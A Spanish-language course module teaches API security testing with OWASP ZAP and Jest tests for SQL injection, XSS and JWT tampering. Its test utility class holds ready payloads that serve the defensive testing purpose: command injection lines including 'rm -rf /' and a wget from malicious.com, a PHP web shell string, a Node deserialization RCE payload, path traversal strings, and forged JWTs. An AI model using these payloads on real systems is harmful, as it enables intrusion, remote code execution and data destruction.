# 🔒 Testing de Seguridad

## 🎯 Objetivo

Implementar testing de seguridad completo para APIs, incluyendo testing de vulnerabilidades OWASP Top 10, testing de autenticación, autorización y protección contra ataques comunes.

---

## 🚀 Configuración de Testing de Seguridad

### **¿Por qué testing de seguridad?**

✅ **Detección de vulnerabilidades** - Identificar agujeros de seguridad  
✅ **Validación de protecciones** - Verificar que las defensas funcionan  
✅ **Cumplimiento de estándares** - OWASP Top 10, NIST, ISO 27001  
✅ **Confianza en producción** - Asegurar que la API es segura  
✅ **Prevención de ataques** - Detectar problemas antes de que ocurran  

---

## 🔧 Setup de Herramientas de Seguridad

### **1. Configuración de OWASP ZAP**

```javascript
// tests/security/owaspZapConfig.js
const { Client } = require('zaproxy');

class OWASPZapConfig {
  constructor() {
    this.zapClient = null;
    this.targetUrl = 'http://localhost:3000';
    this.apiKey = process.env.ZAP_API_KEY || 'your-api-key';
    this.zapUrl = process.env.ZAP_URL || 'http://localhost:8080';
  }

  // Inicializar cliente ZAP
  async initialize() {
    try {
      this.zapClient = new Client({
        apiKey: this.apiKey,
        proxy: this.zapUrl
      });

      // Verificar que ZAP esté funcionando
      const version = await this.zapClient.core.version();
      console.log(`✅ OWASP ZAP conectado - Versión: ${version.version}`);

      return true;
    } catch (error) {
      console.error('❌ Error al conectar con OWASP ZAP:', error);
      return false;
    }
  }

  // Configurar contexto de testing
  async setupContext(contextName = 'Security Test Context') {
    try {
      // Crear nuevo contexto
      const contextId = await this.zapClient.context.newContext(contextName);
      
      // Configurar URLs incluidas
      await this.zapClient.context.includeInContext(contextName, `\\Q${this.targetUrl}\\E.*`);
      
      // Configurar URLs excluidas (endpoints sensibles)
      await this.zapClient.context.excludeFromContext(contextName, `\\Q${this.targetUrl}/api/v1/admin\\E.*`);
      
      console.log(`✅ Contexto de seguridad configurado: ${contextName}`);
      return contextId;
    } catch (error) {
      console.error('❌ Error al configurar contexto:', error);
      throw error;
    }
  }

  // Configurar usuario de testing
  async setupUser(contextName, userCredentials) {
    try {
      const { email, password } = userCredentials;
      
      // Crear usuario en ZAP
      const userId = await this.zapClient.users.newUser(contextName, email);
      
      // Configurar credenciales
      await this.zapClient.users.setUserCredentials(
        contextName,
        userId,
        {
          username: email,
          password: password
        }
      );
      
      // Configurar autenticación
      await this.zapClient.authentication.setAuthenticationMethod(
        contextName,
        'formBasedAuthentication',
        {
          loginUrl: `${this.targetUrl}/api/v1/auth/login`,
          loginRequestData: `email={%username%}&password={%password%}`,
          logoutUrl: `${this.targetUrl}/api/v1/auth/logout`
        }
      );
      
      console.log(`✅ Usuario de testing configurado: ${email}`);
      return userId;
    } catch (error) {
      console.error('❌ Error al configurar usuario:', error);
      throw error;
    }
  }

  // Ejecutar spider para descubrir URLs
  async runSpider(contextName, maxChildren = 10) {
    try {
      console.log('🕷️ Iniciando spider para descubrir URLs...');
      
      const scanId = await this.zapClient.spider.scan({
        url: this.targetUrl,
        contextName: contextName,
        maxChildren: maxChildren
      });
      
      // Esperar a que termine el spider
      let progress = 0;
      while (progress < 100) {
        await new Promise(resolve => setTimeout(resolve, 1000));
        const status = await this.zapClient.spider.status(scanId);
        progress = parseInt(status.status);
        console.log(`🕷️ Spider progreso: ${progress}%`);
      }
      
      console.log('✅ Spider completado');
      return scanId;
    } catch (error) {
      console.error('❌ Error en spider:', error);
      throw error;
    }
  }

  // Ejecutar active scan para vulnerabilidades
  async runActiveScan(contextName, userId = null) {
    try {
      console.log('🔍 Iniciando active scan para vulnerabilidades...');
      
      const scanOptions = {
        url: this.targetUrl,
        contextName: contextName,
        recurse: true
      };
      
      if (userId) {
        scanOptions.userId = userId;
      }
      
      const scanId = await this.zapClient.ascan.scan(scanOptions);
      
      // Esperar a que termine el scan
      let progress = 0;
      while (progress < 100) {
        await new Promise(resolve => setTimeout(resolve, 2000));
        const status = await this.zapClient.ascan.status(scanId);
        progress = parseInt(status.status);
        console.log(`🔍 Active scan progreso: ${progress}%`);
      }
      
      console.log('✅ Active scan completado');
      return scanId;
    } catch (error) {
      console.error('❌ Error en active scan:', error);
      throw error;
    }
  }

  // Obtener reporte de vulnerabilidades
  async getVulnerabilityReport() {
    try {
      // Obtener alertas
      const alerts = await this.zapClient.core.alerts();
      
      // Obtener URLs escaneadas
      const urls = await this.zapClient.core.urls();
      
      // Generar reporte HTML
      const report = await this.zapClient.core.htmlreport();
      
      const vulnerabilityReport = {
        summary: {
          totalUrls: urls.length,
          totalAlerts: alerts.length,
          highRiskAlerts: alerts.filter(alert => alert.risk === 'High').length,
          mediumRiskAlerts: alerts.filter(alert => alert.risk === 'Medium').length,
          lowRiskAlerts: alerts.filter(alert => alert.risk === 'Low').length
        },
        alerts: alerts.map(alert => ({
          name: alert.name,
          risk: alert.risk,
          confidence: alert.confidence,
          url: alert.url,
          description: alert.description,
          solution: alert.solution
        })),
        urls: urls.map(url => url.url),
        htmlReport: report
      };
      
      return vulnerabilityReport;
    } catch (error) {
      console.error('❌ Error al obtener reporte:', error);
      throw error;
    }
  }

  // Limpiar recursos
  async cleanup() {
    try {
      if (this.zapClient) {
        // Limpiar contextos
        const contexts = await this.zapClient.context.listContexts();
        for (const context of contexts) {
          await this.zapClient.context.removeContext(context.name);
        }
        
        console.log('✅ Limpieza de OWASP ZAP completada');
      }
    } catch (error) {
      console.error('❌ Error en limpieza:', error);
    }
  }
}

module.exports = OWASPZapConfig;
```

### **2. Configuración de Tests de Seguridad Personalizados**

```javascript
// tests/security/securityTestUtils.js
const crypto = require('crypto');
const jwt = require('jsonwebtoken');

class SecurityTestUtils {
  constructor() {
    this.testPayloads = {
      // Payloads para SQL Injection
      sqlInjection: [
        "' OR '1'='1",
        "'; DROP TABLE users; --",
        "' UNION SELECT * FROM users --",
        "admin'--",
        "1' OR '1' = '1' --",
        "1; DROP TABLE users; --"
      ],
      
      // Payloads para XSS
      xss: [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "javascript:alert('XSS')",
        "<svg onload=alert('XSS')>",
        "';alert('XSS');//",
        "<iframe src=javascript:alert('XSS')></iframe>"
      ],
      
      // Payloads para NoSQL Injection
      nosqlInjection: [
        '{"$gt": ""}',
        '{"$ne": null}',
        '{"$where": "1==1"}',
        '{"$regex": ".*"}',
        '{"$exists": true}'
      ],
      
      // Payloads para Command Injection
      commandInjection: [
        "; ls -la",
        "| cat /etc/passwd",
        "&& rm -rf /",
        "; whoami",
        "| wget http://malicious.com/script.sh"
      ],
      
      // Payloads para Path Traversal
      pathTraversal: [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "....//....//....//etc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
      ]
    };
  }

  // Generar token JWT malicioso
  generateMaliciousJWT(payload = {}) {
    const maliciousPayload = {
      id: 'malicious-user',
      email: 'malicious@example.com',
      role: 'admin', // Intentar escalar privilegios
      iat: Math.floor(Date.now() / 1000),
      exp: Math.floor(Date.now() / 1000) + 3600,
      ...payload
    };
    
    return jwt.sign(maliciousPayload, 'malicious-secret');
  }

  // Generar token JWT expirado
  generateExpiredJWT(payload = {}) {
    const expiredPayload = {
      id: 'test-user',
      email: 'test@example.com',
      role: 'user',
      iat: Math.floor(Date.now() / 1000) - 7200, // 2 horas en el pasado
      exp: Math.floor(Date.now() / 1000) - 3600, // 1 hora en el pasado
      ...payload
    };
    
    return jwt.sign(expiredPayload, process.env.JWT_SECRET || 'test-secret');
  }

  // Generar token JWT con payload manipulado
  generateManipulatedJWT(originalToken, manipulations = {}) {
    try {
      // Decodificar token sin verificar
      const decoded = jwt.decode(originalToken, { complete: true });
      
      if (!decoded) {
        throw new Error('Token inválido');
      }
      
      // Aplicar manipulaciones
      const manipulatedPayload = {
        ...decoded.payload,
        ...manipulations
      };
      
      // Firmar con secreto diferente
      return jwt.sign(manipulatedPayload, 'different-secret');
    } catch (error) {
      console.error('Error al manipular JWT:', error);
      return null;
    }
  }

  // Generar payloads de prueba
  generateTestPayloads(type, count = 5) {
    const payloads = this.testPayloads[type] || [];
    return payloads.slice(0, count);
  }

  // Generar payload aleatorio
  generateRandomPayload(type) {
    const payloads = this.testPayloads[type] || [];
    if (payloads.length === 0) return null;
    
    const randomIndex = Math.floor(Math.random() * payloads.length);
    return payloads[randomIndex];
  }

  // Generar payloads combinados
  generateCombinedPayloads() {
    const combined = [];
    
    Object.keys(this.testPayloads).forEach(type => {
      this.testPayloads[type].forEach(payload => {
        combined.push({
          type,
          payload,
          description: `Testing ${type} with: ${payload}`
        });
      });
    });
    
    return combined;
  }

  // Generar headers maliciosos
  generateMaliciousHeaders() {
    return {
      'X-Forwarded-For': '192.168.1.1',
      'X-Real-IP': '10.0.0.1',
      'X-Forwarded-Host': 'malicious.com',
      'X-Forwarded-Proto': 'https',
      'X-Original-URL': '/admin',
      'X-Rewrite-URL': '/admin',
      'X-Custom-IP-Authorization': '192.168.1.1',
      'X-Originating-IP': '192.168.1.1',
      'X-Remote-IP': '192.168.1.1',
      'X-Remote-Addr': '192.168.1.1',
      'X-Client-IP': '192.168.1.1',
      'X-Host': 'malicious.com',
      'X-Forwarded-Server': 'malicious.com',
      'X-HTTP-Host-Override': 'malicious.com',
      'Forwarded': 'for=192.168.1.1;by=malicious.com;host=malicious.com'
    };
  }

  // Generar cookies maliciosas
  generateMaliciousCookies() {
    return {
      'sessionId': 'malicious-session-id',
      'userId': 'malicious-user-id',
      'role': 'admin',
      'isAdmin': 'true',
      'authenticated': 'true',
      'csrf': 'malicious-csrf-token'
    };
  }

  // Generar archivo malicioso
  generateMaliciousFile(filename = 'malicious.txt') {
    const maliciousContent = `
      <script>alert('XSS')</script>
      <?php system($_GET['cmd']); ?>
      <%@ Page Language="C#" %>
      <% Response.Write("Hello World"); %>
      <script>eval(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41))</script>
    `;
    
    return {
      filename,
      content: maliciousContent,
      mimetype: 'text/plain',
      size: Buffer.byteLength(maliciousContent, 'utf8')
    };
  }

  // Generar payload de deserialización
  generateDeserializationPayload() {
    return {
      // Payload para Node.js deserialization
      nodejs: {
        rce: '{"rce":"_$$ND_FUNC$$_function(){require(\'child_process\').exec(\'whoami\',function(error, stdout, stderr) { console.log(stdout) })}()_$$ND_FUNC$$_"}',
        prototype: '{"__proto__":{"isAdmin":true}}',
        constructor: '{"constructor":{"prototype":{"isAdmin":true}}}'
      },
      
      // Payload para PHP deserialization
      php: {
        gadget: 'O:8:"Example":1:{s:3:"cmd";s:10:"whoami";}',
        magic: 'a:2:{i:0;s:4:"test";i:1;s:4:"test";}'
      }
    };
  }
}

module.exports = SecurityTestUtils;
```

---

## 🧪 Testing de Vulnerabilidades OWASP Top 10

### **1. Testing de Inyección SQL**

```javascript
// tests/security/sqlInjection.test.js
const request = require('supertest');
const SecurityTestUtils = require('./securityTestUtils');

describe('SQL Injection Security Testing', () => {
  let app;
  let securityUtils;

  beforeAll(() => {
    // Importar la aplicación Express
    app = require('../../src/app');
    securityUtils = new SecurityTestUtils();
  });

  describe('Authentication Endpoints', () => {
    test('should prevent SQL injection in login email field', async () => {
      const sqlPayloads = securityUtils.generateTestPayloads('sqlInjection');
      
      for (const payload of sqlPayloads) {
        const response = await request(app)
          .post('/api/v1/auth/login')
          .send({
            email: payload,
            password: 'password123'
          });

        // No debería retornar información de la base de datos
        expect(response.status).not.toBe(500);
        expect(response.body).not.toHaveProperty('sqlMessage');
        expect(response.body).not.toHaveProperty('error');
        
        // Debería retornar error de validación o credenciales inválidas
        expect([400, 401, 422]).toContain(response.status);
      }
    });

    test('should prevent SQL injection in login password field', async () => {
      const sqlPayloads = securityUtils.generateTestPayloads('sqlInjection');
      
      for (const payload of sqlPayloads) {
        const response = await request(app)
          .post('/api/v1/auth/login')
          .send({
            email: 'test@example.com',
            password: payload
          });

        expect(response.status).not.toBe(500);
        expect(response.body).not.toHaveProperty('sqlMessage');
        expect([400, 401, 422]).toContain(response.status);
      }
    });

    test('should prevent SQL injection in register endpoint', async () => {
      const sqlPayloads = securityUtils.generateTestPayloads('sqlInjection');
      
      for (const payload of sqlPayloads) {
        const response = await request(app)
          .post('/api/v1/auth/register')
          .send({
            name: payload,
            email: 'test@example.com',
            password: 'password123'
          });

        expect(response.status).not.toBe(500);
        expect(response.body).not.toHaveProperty('sqlMessage');
        expect([400, 422]).toContain(response.status);
      }
    });
  });

  describe('User Management Endpoints', () => {
    let authToken;

    beforeAll(async () => {
      // Login como admin
      const response = await request(app)
        .post('/api/v1/auth/login')
        .send({
          email: 'admin@example.com',
          password: 'admin123'
        });
      
      authToken = response.body.data.token;
    });

    test('should prevent SQL injection in user search', async () => {
      const sqlPayloads = securityUtils.generateTestPayloads('sqlInjection');
      
      for (const payload of sqlPayloads) {
        const response = await request(app)
          .get(`/api/v1/users/search?q=${encodeURIComponent(payload)}`)
          .set('Authorization', `Bearer ${authToken}`);

        expect(response.status).not.toBe(500);
        expect(response.body).not.toHaveProperty('sqlMessage');
        expect([400, 404, 422]).toContain(response.status);
      }
    });

    test('should prevent SQL injection in user ID parameter', async () => {
      const sqlPayloads = securityUtils.generateTestPayloads('sqlInjection');
      
      for (const payload of sqlPayloads) {
        const response = await request(app)
          .get(`/api/v1/users/${encodeURIComponent(payload)}`)
          .set('Authorization', `Bearer ${authToken}`);

        expect(response.status).not.toBe(500);
        expect(response.body).not.toHaveProperty('sqlMessage');
        expect([400, 404, 422]).toContain(response.status);
      }
    });
  });

  describe('Product Endpoints', () => {
    test('should prevent SQL injection in product search', async () => {
      const sqlPayloads = securityUtils.generateTestPayloads('sqlInjection');
      
      for (const payload of sqlPayloads) {
        const response = await request(app)
          .get(`/api/v1/products/search?q=${encodeURIComponent(payload)}`);

        expect(response.status).not.toBe(500);
        expect(response.body).not.toHaveProperty('sqlMessage');
        expect([400, 404, 422]).toContain(response.status);
      }
    });

    test('should prevent SQL injection in product category filter', async () => {
      const sqlPayloads = securityUtils.generateTestPayloads('sqlInjection');
      
      for (const payload of sqlPayloads) {
        const response = await request(app)
          .get(`/api/v1/products?category=${encodeURIComponent(payload)}`);

        expect(response.status).not.toBe(500);
        expect(response.body).not.toHaveProperty('sqlMessage');
        expect([400, 404, 422]).toContain(response.status);
      }
    });
  });
});
```

### **2. Testing de Cross-Site Scripting (XSS)**

```javascript
// tests/security/xss.test.js
const request = require('supertest');
const SecurityTestUtils = require('./securityTestUtils');

describe('XSS Security Testing', () => {
  let app;
  let securityUtils;

  beforeAll(() => {
    app = require('../../src/app');
    securityUtils = new SecurityTestUtils();
  });

  describe('Input Validation', () => {
    test('should prevent XSS in user name field', async () => {
      const xssPayloads = securityUtils.generateTestPayloads('xss');
      
      for (const payload of xssPayloads) {
        const response = await request(app)
          .post('/api/v1/auth/register')
          .send({
            name: payload,
            email: 'test@example.com',
            password: 'password123'
          });

        // Debería rechazar el payload malicioso
        expect(response.status).toBe(400);
        expect(response.body.success).toBe(false);
        expect(response.body.error).toContain('validación');
        
        // El payload no debería ser almacenado
        expect(response.body.data).toBeUndefined();
      }
    });

    test('should prevent XSS in product description', async () => {
      const xssPayloads = securityUtils.generateTestPayloads('xss');
      let authToken;

      // Login como admin
      const loginResponse = await request(app)
        .post('/api/v1/auth/login')
        .send({
          email: 'admin@example.com',
          password: 'admin123'
        });
      
      authToken = loginResponse.body.data.token;

      for (const payload of xssPayloads) {
        const response = await request(app)
          .post('/api/v1/products')
          .set('Authorization', `Bearer ${authToken}`)
          .send({
            name: 'Test Product',
            description: payload,
            price: 99.99,
            category: 'test',
            stock: 100
          });

        expect(response.status).toBe(400);
        expect(response.body.success).toBe(false);
        expect(response.body.error).toContain('validación');
      }
    });

    test('should prevent XSS in search queries', async () => {
      const xssPayloads = securityUtils.generateTestPayloads('xss');
      
      for (const payload of xssPayloads) {
        const response = await request(app)
          .get(`/api/v1/products/search?q=${encodeURIComponent(payload)}`);

        // Debería manejar el payload de forma segura
        expect(response.status).not.toBe(500);
        
        // La respuesta no debería contener el payload
        if (response.body.data && response.body.data.products) {
          const responseText = JSON.stringify(response.body);
          expect(responseText).not.toContain('<script>');
          expect(responseText).not.toContain('javascript:');
          expect(responseText).not.toContain('onerror=');
        }
      }
    });
  });

  describe('Output Encoding', () => {
    test('should properly encode user data in responses', async () => {
      // Crear usuario con caracteres especiales
      const specialChars = {
        name: 'Test<script>alert("XSS")</script>User',
        email: 'test<script>alert("XSS")</script>@example.com',
        password: 'password123'
      };

      const response = await request(app)
        .post('/api/v1/auth/register')
        .send(specialChars);

      // Debería rechazar el registro
      expect(response.status).toBe(400);
      expect(response.body.success).toBe(false);
    });

    test('should properly encode product data in responses', async () => {
      const response = await request(app)
        .get('/api/v1/products');

      if (response.body.data && response.body.data.products) {
        const responseText = JSON.stringify(response.body);
        
        // Verificar que no hay scripts en la respuesta
        expect(responseText).not.toContain('<script>');
        expect(responseText).not.toContain('javascript:');
        expect(responseText).not.toContain('onerror=');
        expect(responseText).not.toContain('onload=');
      }
    });
  });
});
```

---

## 🔐 Testing de Autenticación y Autorización

### **1. Testing de JWT**

```javascript
// tests/security/jwtSecurity.test.js
const request = require('supertest');
const SecurityTestUtils = require('./securityTestUtils');

describe('JWT Security Testing', () => {
  let app;
  let securityUtils;

  beforeAll(() => {
    app = require('../../src/app');
    securityUtils = new SecurityTestUtils();
  });

  describe('Token Validation', () => {
    test('should reject expired tokens', async () => {
      const expiredToken = securityUtils.generateExpiredJWT();
      
      const response = await request(app)
        .get('/api/v1/users/profile')
        .set('Authorization', `Bearer ${expiredToken}`);

      expect(response.status).toBe(401);
      expect(response.body.success).toBe(false);
      expect(response.body.error).toContain('token');
    });

    test('should reject manipulated tokens', async () => {
      // Obtener token válido primero
      const loginResponse = await request(app)
        .post('/api/v1/auth/login')
        .send({
          email: 'test@example.com',
          password: 'password123'
        });
      
      const validToken = loginResponse.body.data.token;
      
      // Manipular el token
      const manipulatedToken = securityUtils.generateManipulatedJWT(validToken, {
        role: 'admin'
      });

      if (manipulatedToken) {
        const response = await request(app)
          .get('/api/v1/admin/users')
          .set('Authorization', `Bearer ${manipulatedToken}`);

        expect(response.status).toBe(401);
        expect(response.body.success).toBe(false);
      }
    });

    test('should reject tokens with invalid signature', async () => {
      const maliciousToken = securityUtils.generateMaliciousJWT();
      
      const response = await request(app)
        .get('/api/v1/users/profile')
        .set('Authorization', `Bearer ${maliciousToken}`);

      expect(response.status).toBe(401);
      expect(response.body.success).toBe(false);
    });

    test('should reject tokens without Bearer prefix', async () => {
      const loginResponse = await request(app)
        .post('/api/v1/auth/login')
        .send({
          email: 'test@example.com',
          password: 'password123'
        });
      
      const token = loginResponse.body.data.token;
      
      const response = await request(app)
        .get('/api/v1/users/profile')
        .set('Authorization', token); // Sin 'Bearer '

      expect(response.status).toBe(401);
      expect(response.body.success).toBe(false);
    });
  });

  describe('Role-Based Access Control', () => {
    test('should prevent role escalation', async () => {
      // Login como usuario normal
      const userResponse = await request(app)
        .post('/api/v1/auth/login')
        .send({
          email: 'user@example.com',
          password: 'password123'
        });
      
      const userToken = userResponse.body.data.token;
      
      // Intentar acceder a endpoint de admin
      const response = await request(app)
        .get('/api/v1/admin/users')
        .set('Authorization', `Bearer ${userToken}`);

      expect(response.status).toBe(403);
      expect(response.body.success).toBe(false);
      expect(response.body.error).toContain('autorizado');
    });

    test('should enforce proper role permissions', async () => {
      // Login como admin
      const adminResponse = await request(app)
        .post('/api/v1/auth/login')
        .send({
          email: 'admin@example.com',
          password: 'admin123'
        });
      
      const adminToken = adminResponse.body.data.token;
      
      // Admin debería poder acceder a endpoint de admin
      const adminAccessResponse = await request(app)
        .get('/api/v1/admin/users')
        .set('Authorization', `Bearer ${adminToken}`);

      expect(adminAccessResponse.status).toBe(200);
      expect(adminAccessResponse.body.success).toBe(true);
    });
  });
});
```

---

## 📚 Próximos Pasos

### **Después de completar el testing de seguridad:**

1. ✅ **Configuración de OWASP ZAP** implementada
2. ✅ **Utilidades de testing de seguridad** implementadas
3. ✅ **Testing de inyección SQL** implementado
4. ✅ **Testing de XSS** implementado
5. ✅ **Testing de JWT** implementado

### **Próximo paso:**
- [Implementar validación avanzada](05-advanced-validation.md)

---

## 🔗 Recursos Adicionales

### **Documentación:**
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [OWASP ZAP](https://www.zaproxy.org/)
- [JWT Security Best Practices](https://auth0.com/blog/a-look-at-the-latest-draft-for-jwt-bcp/)
- [Node.js Security Best Practices](https://nodejs.org/en/docs/guides/security/)

---

*Contenido del Módulo 5: Testing y Validación Avanzada*
*Archivo: 04-security-testing.md*
